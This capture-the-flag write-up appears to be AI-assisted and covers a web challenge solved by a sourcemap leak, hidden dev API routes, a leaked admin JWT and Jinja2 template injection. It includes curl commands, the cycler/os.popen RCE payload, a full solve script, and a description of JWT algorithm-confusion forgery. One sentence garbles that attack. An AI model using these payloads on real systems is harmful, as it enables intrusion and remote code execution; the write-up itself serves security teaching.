# boroGPT · web · 200 pts

> **Archive Writeup** — detailed/educational (Markdown only; no `.tex`/`.pdf`, ADR-0003).

**Flag:** `boroCTF{pub1ic_k3y_g0es_both_ways}`

## Challenge

> Introducing boroGPT, boroAI's cutting-edge large language model that will revolutionize the way you think about chatbots! Our engineers have been hard at work building the most secure, scalable, and enterprise-ready AI platform the world has ever seen!

Remote: `https://mx7pk2qw9nr4slvt.boroctf.com/`

No handout files — remote only.

## Recon

Landing page serves a chatbot UI. The only visible surface is `POST /api/v1/chat`, which returns canned responses from a random pool — a non-LLM stub. Wordlist fuzzing on v1 yields nothing interesting.

The real lead comes from the JS bundle. `index.html` loads `/static/main.js` (webpack-bundled, obfuscated), which ends with `sourceMappingURL=main.js.map`. Fetching `/static/main.js.map` returns 200 and exposes the full unminified source tree, including `src/api/client.js` bearing the comment **"Legacy dev client - DO NOT SHIP"**.

That file documents three hidden v0 routes, all gated on the custom request header `X-Dev-Mode: true`:

| Route | Method | Purpose |
|---|---|---|
| `/api/v0/users` | GET | User table dump |
| `/api/v0/render` | POST | Jinja2 template renderer |
| `/api/v0/jwks` | GET | RSA public key (JWK Set) |

Without the header these endpoints return 404. With it they are live.

## Vulnerability / key insight

Two independent weaknesses stack into a short chain:

**1. Dev artefact shipped to production — sourcemap + hidden routes.**
Webpack source maps are a common information-leak vector: they are generated during development, and forgetting to strip them before a production build exposes the full pre-minification source. Here, the map reveals an entire undocumented API surface that was never meant to be reachable. The gating mechanism (`X-Dev-Mode: true`) is security-through-obscurity — once you know the header name from the sourcemap, the gate is open.

**2. Leaked credential + Server-Side Template Injection (SSTI).**
`GET /api/v0/users` returns the user table including a `sample_token` field for the admin row — a fully valid RS256 JWT (claims `{"sub":"admin","role":"admin","iss":"borogpt-dev"}`). The flag name *"public key goes both ways"* alludes to the intended solve path: use the RSA public key from `/api/v0/jwks` to forge a JWT signed with the *private* key variant of the `none`/HMAC confusion attack (or the public-key-as-HMAC trick). In practice the debug token in the users table makes key-confusion unnecessary — it's already a live admin credential.

With the admin JWT, `POST /api/v0/render` accepts a JSON body `{"template": "..."}` and renders it through Jinja2. Jinja2 SSTI is a well-known class: Python's template engine gives access to the object graph, so from any builtin object one can walk `__globals__` to reach `os` and spawn arbitrary shell commands. The classic gadget via `cycler` works here:

```
{{ cycler.__init__.__globals__.os.popen("cat /flag.txt").read() }}
```

The server runs as root inside a container, so there are no permission barriers to reading `/flag.txt`.

**General lesson:** Always fetch `<bundle>.js.map` on any webpack/bundler app — it is the single highest-yield passive recon step for JS-heavy targets. And whenever a web endpoint renders user-controlled strings through a server-side template engine, treat it as SSTI regardless of what the UI says it does.

## Exploitation

### Step 1 — Discover the sourcemap

```bash
curl -sk https://mx7pk2qw9nr4slvt.boroctf.com/static/main.js.map \
  | python3 -m json.tool | head -40
# -> "sources": ["src/api/client.js", ...]
# -> "sourcesContent": ["// Legacy dev client - DO NOT SHIP\n..."]
```

The source content reveals the three v0 routes and the `X-Dev-Mode: true` header requirement.

### Step 2 — Leak the admin JWT

```bash
curl -sk -H "X-Dev-Mode: true" \
  https://mx7pk2qw9nr4slvt.boroctf.com/api/v0/users
```

Response (abbreviated):

```json
[
  {"username": "admin", "role": "admin",
   "sample_token": "eyJhbGciOiJSUzI1NiIsImtpZCI6ImJvcm9ncHQta2V5LXYxIn0..."}
]
```

### Step 3 — Confirm JWKS (optional, for the intended path)

```bash
curl -sk -H "X-Dev-Mode: true" \
  https://mx7pk2qw9nr4slvt.boroctf.com/api/v0/jwks
```

Returns the RSA public key. The intended path would be to use this key in a public-key-as-HMAC JWT confusion attack — sign a forged JWT with `HS256` using the PEM-encoded public key as the HMAC secret, exploiting libraries that trust the `alg` header. The leaked `sample_token` short-circuits this.

### Step 4 — SSTI RCE via /api/v0/render

Confirm injection works:

```bash
curl -sk -H "X-Dev-Mode: true" \
  -H "Authorization: Bearer $TOK" \
  -H "Content-Type: application/json" \
  -d '{"template":"{{7*7}}"}' \
  https://mx7pk2qw9nr4slvt.boroctf.com/api/v0/render
# -> {"output": "49"}
```

Read the flag:

```bash
PAYLOAD='{"template":"{{ cycler.__init__.__globals__.os.popen(\"cat /flag.txt\").read() }}"}'
curl -sk -H "X-Dev-Mode: true" \
  -H "Authorization: Bearer $TOK" \
  -H "Content-Type: application/json" \
  -d "$PAYLOAD" \
  https://mx7pk2qw9nr4slvt.boroctf.com/api/v0/render
# -> {"output": "boroCTF{pub1ic_k3y_g0es_both_ways}\n"}
```

### Final solve script (`solve/attempt-claude-02/solve.sh`)

```bash
#!/usr/bin/env bash
# boroGPT solve — sourcemap leak -> /api/v0 dev routes -> leaked admin JWT -> Jinja2 SSTI RCE
set -euo pipefail
URL="https://mx7pk2qw9nr4slvt.boroctf.com"
DEV="X-Dev-Mode: true"

# 1. recover hidden routes from the source map
curl -sk "$URL/static/main.js.map" | grep -o 'DO NOT SHIP' >/dev/null && echo "[*] legacy dev client found in sourcemap"

# 2. leak admin debug token from /api/v0/users
TOK=$(curl -sk -H "$DEV" "$URL/api/v0/users" \
  | python3 -c 'import sys,json;print([u for u in json.load(sys.stdin) if u.get("role")=="admin"][0]["sample_token"])')
echo "[*] leaked admin token: ${TOK:0:40}..."

# 3. Jinja2 SSTI RCE via /api/v0/render
PAYLOAD='{"template":"{{ cycler.__init__.__globals__.os.popen(\"cat /flag.txt\").read() }}"}'
FLAG=$(curl -sk -H "$DEV" -H "Authorization: Bearer $TOK" \
  -H "Content-Type: application/json" -d "$PAYLOAD" "$URL/api/v0/render" \
  | python3 -c 'import sys,json;print(json.load(sys.stdin)["output"].strip())')
echo "[+] FLAG: $FLAG"
```

## Flag & lesson

```
boroCTF{pub1ic_k3y_g0es_both_ways}
```

The flag name encodes the intended insight: an RSA public key "goes both ways" — it can be abused as an HMAC secret to forge JWTs in a public-key-as-HMAC confusion attack (`alg: HS256`, secret = PEM public key). In practice the challenge also leaked the debug admin token directly, so key confusion wasn't required.

Three reusable takeaways:
1. **Always check for `.js.map` files** on webpack apps — they expose the full unminified source and are one of the most reliable passive recon steps in web CTF.
2. **Hidden-by-header is not hidden** — once the header name leaks (via the sourcemap or any other source), all "obscurity gating" collapses.
3. **SSTI via Jinja2**: when a server renders user-controlled strings, the `cycler.__init__.__globals__.os.popen(...)` gadget gives direct RCE regardless of what the endpoint claims to do.
